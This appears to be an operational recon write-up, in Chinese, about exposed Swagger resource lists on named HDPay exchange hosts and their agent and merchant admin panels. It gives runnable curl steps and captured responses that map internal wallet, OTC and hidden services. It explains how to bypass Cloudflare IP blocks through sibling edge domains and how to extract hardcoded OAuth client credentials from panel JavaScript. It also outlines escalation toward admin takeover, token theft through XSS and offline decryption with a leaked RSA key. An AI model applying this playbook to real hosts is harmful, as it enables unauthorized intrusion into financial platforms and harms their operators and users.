# HDPay 系白标交易所 · 边缘/后台 Swagger 资源清单非预期暴露

> 本条目由同一暴露点的多次独立验证合并而成（finding_id=589 首发、604 复测+横推、614 换非 CF 前置主机复测、629 补代理/商户后台面板），结论一致。
> 注：真实路径为 `/swagger-resources`；部分转写材料里出现的 `/swagger-resoucommand execution validations` 是文本污染，别照抄。

## 结论一句话

边缘 API 主机（前置可为 Cloudflare / 腾讯 EdgeOne / 阿里 ESA）的 **Springfox `/swagger-resources` 非预期暴露**，直接返回 11 个上游微服务的名字与命名空间 + 各自 `/v2/api-docs` 地址；`/doc.html`（Knife4j UI）与 `/swagger-resources/configuration/ui` 同权限匿名可读。
代理后台（`agent.<brand>.app`，context path `/agentApi/`）与商户后台（`member.<brand>.app`，context path `/merchApi/`）的同款端点也在各自的 context path 下匿名可读，且两个面板的前端 JS 硬编码了各自的 OAuth client 凭据。
底层 `/<ns>/v2/api-docs` 与业务接口仍受统一 token / Spring Security 校验（401），故定级为 **信息泄露（内部服务地图）**，而非非预期读文档或后台接管。

## 泄露内容（API 边缘，实测 1329 字节）

```
GET /swagger-resources  HTTP/1.1
Host: tbuexgfx.hdpay.app        # 或 ytlaiqqb.mtmfxyme.wang，同一后端，字节数一致
User-Agent: Mozilla/5.0

HTTP/1.1 200 (application/json, 1329 bytes)
[{"name":"Client-Auth",             "url":"/auth/v2/api-docs",          "swaggerVersion":"2.0","location":"/auth/v2/api-docs"},
 {"name":"Client-Auth-<randA>",     "url":"/<randA>/v2/api-docs"},
 {"name":"Client-Server-<randB>",   "url":"/<randB>/v2/api-docs"},
 {"name":"Client-Server-Otc",       "url":"/otc/v2/api-docs"},
 {"name":"Client-Server-<randC>"},
 {"name":"Client-Server-Wallet"},
 {"name":"Client-Server-<randD>"},
 {"name":"Client-Server-Chat"},
 {"name":"Client-Server-<randE>"},
 {"name":"Client-Server-Websocket"},
 {"name":"Client-Server-<hex>",     "url":"/<hex>/v2/api-docs"}]
```

实测的 11 个命名空间（留档具体值便于同族比对；`<randX>` = 混入随机串的隐藏命名空间）：

| name | namespace |
|---|---|
| Client-Auth | /auth |
| Client-Auth-AnMjSjfe87 | /AnMjSjfe87 |
| Client-Server-MqsD5q1Y | /MqsD5q1Y |
| Client-Server-Otc | /otc |
| Client-Server-LPcZurZwlF | /LPcZurZwlF |
| Client-Server-Wallet | /wallet |
| Client-Server-MaILucV5CZ | /MaILucV5CZ |
| Client-Server-Chat | /chat |
| Client-Server-RjPipQorUP | /RjPipQorUP |
| Client-Server-Websocket | /websocket |
| Client-Server-1c67bc3d80ca3 | /1c67bc3d80ca3 |

同一 App 主机表里的另一入口 `api.hdpay.app` 返回的是**另一组、更短（335B）**的分组：

```
GET /swagger-resources  Host: api.hdpay.app → 200, 335B
[{"name":"Open-Server","url":"/open/v2/api-docs"},
 {"name":"Member-Auth","url":"/9991b68/v2/api-docs"},
 {"name":"Client-Server-MqsD5q1Y","url":"/MqsD5q1Y/v2/api-docs"}, ...]
```

**业务价值**：`auth` 之外还有 `otc`、`wallet`（资金）、`chat`、`websocket`，以及 5 个随机串命名空间（多为「不对外」的内部/内部管理服务，命名不按惯例就是为了不被枚举——Swagger 列表把它们全抖出来了）。这张表就是后续做 BFLA / 垂直访问控制验证 / IDOR 时的接口寻址地图。

## 前置绕过（本轮最有复用价值的一点）

同一账号体系下多个边缘主机挂了不同前置，主域名走 Cloudflare、备用 API 域走腾讯 EdgeOne / 阿里 ESA：

| 主机 | 前置 | /doc.html | /pc.html 或根 |
|---|---|---|---|
| vnolth0w.mtmfxyme.wang | Cloudflare | 404 | 403（CF 封执行机 IP） |
| tbuexgfx.hdpay.app | 腾讯 EdgeOne（CNAME `*.eo.dnse4.com`） | 200 | — |
| ytlaiqqb.mtmfxyme.wang | 边沿前置 | 200 | — |
| niqiowzu.jlvrwgne.link | 阿里 ESA | — | — |

→ 在 CF 封 IP / 对路径做 WAF/404 管控时，**换到同族备用 API 域即可整体绕过 CF 边缘**（原始后端同一套）。

## 复现步骤

### 1. 资源清单（定生死）
```bash
H=https://<edge-host>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS --noproxy '*' -A "$UA" -D - "$H/swagger-resources" -o sw.json | head -20
python3 -c 'import json;d=json.load(open("sw.json"));print(len(d));[print(x["name"], x.get("url")) for x in d]'
```
判据：`HTTP 200` + `content-type: text/json`（或 application/json）+ 顶层是数组 + 每项有 `name`/`url`。

### 2. UI 与配置端点
```bash
curl -sS --noproxy '*' -A "$UA" -o doc.html -w '%{http_code} %{size_download} %{content_type}\n' "$H/doc.html"
grep -oE 'knife4j[a-zA-Z0-9./_-]*' doc.html | head

curl -sS --noproxy '*' -A "$UA" -w '\n%{http_code} %{content_type}\n' "$H/swagger-resources/configuration/ui"
```
判据：doc.html → `200 text/html` 且内容含 `webjars/knife4j-*-ui`；configuration/ui → `200 application/json`。

### 3. 底层文档是否也裸奔（决定定级）
```bash
# 不带 token
curl -sS --noproxy '*' -A "$UA" -w '\n%{http_code}\n' "$H/wallet/v2/api-docs"
# 带一个明显无效的 token
curl -sS --noproxy '*' -A "$UA" -H 'Authorization: Bearer test' -w '\n%{http_code}\n' "$H/wallet/v2/api-docs"
```
本族实测：
- 无 Authorization → 业务层伪 200 / `{"code":500,"message":"当前请求协议已失效，请联系客服处理！"}`（不是文档）
- `Authorization: Bearer test` → `401` + `{"code":500,"message":"访问令牌不合法"}`
- 随机串命名空间（`/1c67bc3d80ca3/v2/api-docs`）→ `401 {"code":500,"message":"当前请求协议已失效，请联系客服处理！"}`
- `/auth/v2/api-docs` → Spring Security `401 {"status":401,"error":"Unauthorized","path":"/v2/api-docs"}`

→ 网关对 `/<ns>/v2/api-docs` 走统一 token 过滤器；只有资源清单/UI 这类「框架自带静态端点」漏了鉴权。

若任一 ns 直接返回 `{"swagger":"2.0","paths":{...}}`，则升级为非预期接口文档全量泄露，按 paths 清单继续做 BFLA/IDOR；响应若是 HDPay 自研加密信封（`encrypt-key` 头 + AES-256-ECB），可用站点前端 bundle 里硬编码的 RSA 私钥离线解密（见 kb#39485）。

## 附：代理后台 / 商户后台（agent / member 面板）同款暴露（finding_629 合并）

同一家族里，**代理后台**与**商户后台**这两个管理面板把 Swagger 端点挂在自己的 context path 下，根域同样匿名可读，且面板前端 bundle 里另外硬编码了各自的 OAuth client 凭据。

### 关键差异：路径前缀不是根

| 面板 | 主机形态 | context path | 文档端点 |
|---|---|---|---|
| 代理后台 | `agent.<brand>.app` | `/agentApi/` | `/agentApi/swagger-resources`、`/agentApi/doc.html` |
| 商户后台 | `member.<brand>.app` | `/merchApi/` | `/merchApi/swagger-resources`、`/merchApi/doc.html` |

→ 在面板根域直接打 `/swagger-resources` 是 **404**（只有 SPA 外壳）；前缀要从面板自己的 `/static/js/*.js` 里 grep 出来（axios baseURL / `agentApi` / `merchApi` 字符串），或从任意一条登录请求的 path 观察。

### 实测请求（零凭据）

```http
GET https://agent.hdpay.app/agentApi/swagger-resources HTTP/1.1
Host: agent.hdpay.app
User-Agent: <浏览器 UA>

HTTP/1.1 200
[{"name":"Agent-Server-System","url":"/system/v2/api-docs","swaggerVersion":"2.0"},
 {"name":"Agent-Server-System-Websocket","url":"/websocket/ws/v2/api-docs"}]
```

```http
GET https://member.hdpay.app/merchApi/swagger-resources HTTP/1.1
Host: member.hdpay.app

HTTP/1.1 200
[{"name":"Member-Server-System","url":"/system/v2/api-docs"}]
```

```http
GET https://member.hdpay.app/merchApi/doc.html HTTP/1.1
→ 200 text/html  <title>knife4j 接口文档</title>
GET https://agent.hdpay.app/agentApi/doc.html → 200 knife4j
```

### 面板前端 bundle 硬编码 OAuth client

```bash
curl -sS --noproxy '*' -A "$UA" https://agent.hdpay.app/static/js/app.<hash>.js  | grep -oE 'Basic [A-Za-z0-9+/=]+'
curl -sS --noproxy '*' -A "$UA" https://member.hdpay.app/static/js/index.<hash>.js | grep -oE 'Basic [A-Za-z0-9+/=]+'
# 实测：app.<hash>.js 内 Authorization: "Basic <REDACTED>" → base64 解码 = agent:<REDACTED>
#       index.<hash>.js 内 Authorization: "Basic <REDACTED>" → base64 解码 = member:<REDACTED>
```

**要点**：面板 client 与主站 bundle 的 client（见 kb#39485）**不是同一套**，client_id 就是 `agent` / `member`。所以每换一个面板都要现取，不要跨站/跨面板套用。

### 阴性对照（决定定级）

```http
GET /agentApi/system/user/list                     → 401 {"status":401,"error":"Unauthorized","path":"/user/list"}
GET /agentApi/system/user/getuserprofile?userid=1  → 401
GET /agentApi/system/v2/api-docs                   → 401
POST /auth/oauth/token  grant_type=client_credentials&scope=all → {"message":"认证失败"}
```

→ 业务接口与 api-docs 正文都要 token；client_credentials 不被接受（只支持 password grant），拿到 client 凭据也开不出 token。故本条只到 **信息泄露（low）**：分组名 + api-docs 寻址路径 + client_id:secret。

### 升级路径

- 任一 `<ns>/v2/api-docs` 若直接回 `{"swagger":"2.0","paths":{...}}` → 立刻按 paths 做 BFLA / 垂直访问控制验证（`/system/user/list`、`/system/role/**`、权限菜单、导出类接口）。
- 若从其它渠道拿到后台账号，用面板自己的 `Basic <client>` + `grant_type=password` 打 `/auth/oauth/token`，成功即管理后台接管（Critical）。
- 面板同源 XSS / 未校验跳转（见 kb#39505）可用来读后台 token，两者组合值得一起试。

## 横纵向扩面

- **横向（本轮实证）**：App 内置 API 主机表里挂了多个备用域，逐个重放步骤 1–3。同族可用边缘：`tbuexgfx.hdpay.app`、`ytlaiqqb.mtmfxyme.wang`、`api.hdpay.app`、`oouqwkjx.kbxkwce.cc`、`www.odpfqguptudg.com`、`niqiowzu.jlvrwgne.link`（阿里 ESA）；主站 `vnolth0w.mtmfxyme.wang` 同路径 `404 nginx/1.31.9`、直连 `403`（CF 封 IP）。暴露只在备用 API 域/面板域，别因主站 404/403 就收工。不同主机给出的分组子集可能不同（11 组 1329B vs 3 组 335B），都要跑。
- **面板面（finding_629 实证）**：`agentApi` / `merchApi` 两个 context path 都要打，各自独立一套微服务分组。
- **纵向**：拿到命名空间后，用 `401 vs 200` 差分批量筛「真裸奔」的微服务，重点关注 wallet / otc / 随机串命名空间里是否有 `/v1/public/**`、`/admin/**`、导出类接口。

## 常见失败原因

1. 走系统代理/平台 mitm → 拿到代理页或 CF 挑战页的假 200。必须 `--noproxy '*'`，并核对 content-type 与 body 结构。
2. 路径写错：正确是 `/swagger-resources`（Springfox）；少 s 或照抄被污染的转写文本会 404。
3. 只打主站域：SPA 外壳对任意路径回 `index.html` 200，看起来"活着"其实没有后端。
4. 把业务层伪 200（`{"code":500,...}`）当成文档可读；要看能否 `json.loads` 出 `paths`/`definitions`。
5. 该端点对 UA 有要求的环境，漏带浏览器 UA 会被边缘直接 403/WAF 页。
6. 被 CF 403 挡住时不换前置主机，直接判"不可达"——备用 API 域在 EdgeOne/ESA 上往往是通的。
7. 打管理面板时漏了 context path：面板根域只回 SPA 外壳，`/agentApi/swagger-resources`、`/merchApi/swagger-resources` 才是真端点。前缀从面板 bundle 里 grep，别猜。
8. 把「拿到 client_id:secret」当成已接管后台：本族只支持 password grant，`client_credentials` 直接回 `{"message":"认证失败"}`，必须另找账号或在 password grant 侧突破，否则只能按信息泄露定级。